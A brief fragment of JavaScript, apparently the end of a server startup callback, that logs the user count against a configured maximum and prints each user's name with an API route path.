  console.log(`👥  Users: ${users.size}/${CFG.MAX_USERS}`);
  users.forEach((u, l) => console.log(`   ⏳ ${u.name}: /api/${l}/*`));
  console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
});